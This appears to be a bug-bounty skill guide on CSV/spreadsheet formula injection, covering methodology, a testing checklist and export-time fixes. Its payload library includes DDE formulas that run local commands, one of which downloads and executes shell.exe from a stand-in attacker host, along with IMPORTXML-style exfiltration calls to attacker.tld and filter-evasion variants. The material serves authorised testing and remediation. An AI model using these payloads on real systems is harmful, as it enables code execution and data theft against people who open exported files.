---
name: bb-csv-formula-injection
description: "Spreadsheet injection: formula payloads into CSV/XLSX exports."
---

# CSV / Spreadsheet Formula Injection — Bug Bounty Skill

## Overview

A CSV export is data — until a spreadsheet application opens it. Cells beginning with a formula trigger
character are **interpreted as formulas**, so a value the application stored as a harmless string executes
in the spreadsheet of whoever opens the export. The chain that matters:

```
user input  ->  export  ->  opened in spreadsheet software
```

The attacker controls the value; the victim is an analyst, support agent, or finance user who opens the
report. That makes this a **client-side execution** class where the trigger is a data export rather than a
web page — which is why it is missed: nobody tests the CSV.

**Where it appears:**

- Export features: reports, statements, order lists, user lists, audit logs, analytics downloads.
- Any user-controlled field that later lands in a spreadsheet column — a display name, a support-ticket
  subject, a company name supplied at signup, a comment.
- Back-office tooling that ingests CSVs from untrusted sources.
- Integrations that push data into Google Sheets or Excel Online.

**Test only where client-side execution is explicitly in scope.** These payloads invoke local commands or
make outbound requests; prefer lab targets and document consent. Do not target end users.

## Techniques & Methodology

### 1. Find the export path and the fields that reach it

Identify every export (CSV, XLSX, TSV) and, critically, which **user-controlled** fields appear as columns.
The easiest entry point is a field you can set early — a display name or company name — that you know will
appear in an administrative export you never see. That is the blind case: you cannot read the export, but
the value is in it.

### 2. Test the trigger characters

A cell is evaluated only if it begins with one of the trigger characters:

```
=
+
-
@
```

Also test the Unicode lookalikes of these, since a filter that strips the ASCII form may miss them.

Submit a field value that begins with each trigger and a benign arithmetic expression, then request the
export and open it in a spreadsheet:

```
=1+1
+1+1
-1+1
@SUM(1+1)
```

If the cell shows `2` rather than the literal `=1+1`, the field is a formula-injection sink. The arithmetic
probe is inert — use it before anything more impactful.

### 3. Escalate to command execution (DDE)

Dynamic Data Exchange is the historical route from a spreadsheet cell to a local command. On Windows, a
cell can invoke a program through the DDE mechanism:

```
=cmd|'/C calc'!A0
=2+5+cmd|' /C calc'!A0
=cmd|' /C powershell IEX(wget attacker.tld/shell.exe)'!A0
DDE("cmd";"/C calc";"!A0")A0
=rundll32|'URL.dll,OpenURL calc.exe'!A
```

A user opening the export is prompted to enable the external content — a modern spreadsheet shows a
security warning, which is why the payload is often downgraded. Note the prompt in your report; it does not
make the bug invalid, but it changes the severity honestly.

### 4. Use the cloud-sheet primitives for exfiltration

Where the export is imported into **Google Sheets**, or a sheet pulls data from an untrusted CSV, these
functions cause outbound requests and cross-document pulls — a cleaner exfiltration path that avoids local
execution entirely:

```
=IMPORTXML("http://attacker.tld/", "//a/@href")
=IMPORTHTML("http://attacker.tld/table", "table", 1)
=IMPORTFEED("http://attacker.tld/feed.xml")
=IMPORTDATA("http://attacker.tld/data.csv")
=IMPORTRANGE("spreadsheet_url", "range")
```

`IMPORTXML` and friends are valuable because they **exfiltrate data in the URL** — bend the query string to
include adjacent cell contents and you read the row.

### 5. Test obfuscation against a naive filter

A filter that blocks the obvious `=cmd|` pattern can be worked around with spacing, dispersed characters, or
splitting the trigger from the payload:

```
AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A
=         cmd|'/c calc.exe'!A
```

Test whether the export-time sanitizer covers the *concept* or only one string.

### 6. Confirm and record

Submit the value, export, open in a spreadsheet, and record which function executed and what network side
effect occurred (an OOB callback for the `IMPORT*` family). Use a benign payload — `=1+1` for the container
test, an `IMPORTXML` pointing at your listener for the exfiltration test — never a real command.

## Payload / Script Library

Triage probes (inert — prove the cell is evaluated):

```
=1+1
+1+1
-1+1
@SUM(1+1)
```

A minimal CSV that demonstrates the sink:

```csv
name,value
test,=1+1
test,+1+1
test,-1+1
test,@SUM(1+1)
```

DDE / command execution:

```
=cmd|'/C calc'!A0
=2+5+cmd|' /C calc'!A0
=cmd|' /C powershell IEX(wget attacker.tld/shell.exe)'!A0
DDE("cmd";"/C calc";"!A0")A0
=rundll32|'URL.dll,OpenURL calc.exe'!A
```

Cloud-sheet exfiltration primitives:

```
=IMPORTXML("http://attacker.tld/", "//a/@href")
=IMPORTHTML("http://attacker.tld/table", "table", 1)
=IMPORTFEED("http://attacker.tld/feed.xml")
=IMPORTDATA("http://attacker.tld/data.csv")
=IMPORTRANGE("spreadsheet_url", "range")
```

Filter-evasion shapes:

```
AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A
=         cmd|'/c calc.exe'!A
```

## Tools

- **A spreadsheet application** (Excel, LibreOffice Calc, Google Sheets) — required to confirm; the payload
  only manifests when opened.
- **An OOB listener** — for the `IMPORT*` family, which makes an outbound request you can observe.
- **Burp Suite** — to submit the field value; the export is often a separate authenticated request.
- **A CSV/TSV viewer that does *not* evaluate** (`column -t`, `cut`) — to confirm what was actually written
  to the file, separately from what a spreadsheet does with it.
- **The export column list** — you need to know which field of yours lands in which column.

## Testing Checklist

- [ ] Enumerate every export feature (report, statement, list, audit log, analytics).
- [ ] Identify which user-controlled fields appear as columns.
- [ ] Submit `=1+1`, `+1+1`, `-1+1`, `@SUM(1+1)` in a field you know is exported.
- [ ] Download the export and open it in a spreadsheet; check whether the cell evaluates.
- [ ] Confirm what was written to the file with a non-evaluating viewer.
- [ ] Test the Unicode lookalikes of the trigger characters.
- [ ] Test the DDE command-execution forms on a lab target.
- [ ] Test the `IMPORT*` primitives with an OOB listener.
- [ ] Test spacing/dispersion obfuscation against any export-time sanitizer.
- [ ] Determine whether the fix prefixes (`'`), strips triggers, or neutralizes lookalikes.
- [ ] Confirm client-side execution is in scope before using anything beyond the arithmetic probe.

## Notes & Edge Cases

- **Read the program policy first.** Payloads that invoke local commands or make remote fetches are
  impactful, and some programs exclude client-side execution tests outright. Prefer lab targets.
- **The security prompt is real but not a fix.** Modern Excel/Sheets warn before enabling DDE or external
  data. Report the prompt honestly rather than claiming silent execution.
- **The arithmetic probe is the right first test.** `=1+1` proving the cell evaluates is the finding; the
  command payload is the escalation.
- **A filter on the obvious string is not a fix.** Test spacing, dispersion and Unicode lookalikes — a
  sanitizer that covers `=cmd|` but not `@` or `+` leaves the class open.
- **The blind case is the common one for a bug bounty hunter.** You often cannot read the administrative
  export your value lands in. Submit the probe, and report on the strength of the field→export chain plus
  whatever proof the program permits.
- **`IMPORTXML` is often the cleanest proof.** It produces an observable outbound request to a host you
  control, which is evidence without needing to read the victim's spreadsheet.
- **The fix belongs at export time**, not in the field: strip or escape the leading trigger characters (and
  their lookalikes), or force text interpretation with a leading `'`.
- **Combine with injection and business-logic classes.** If the field is also an injection sink or reaches
  a reporting query, the export is one of several sinks for the same value.
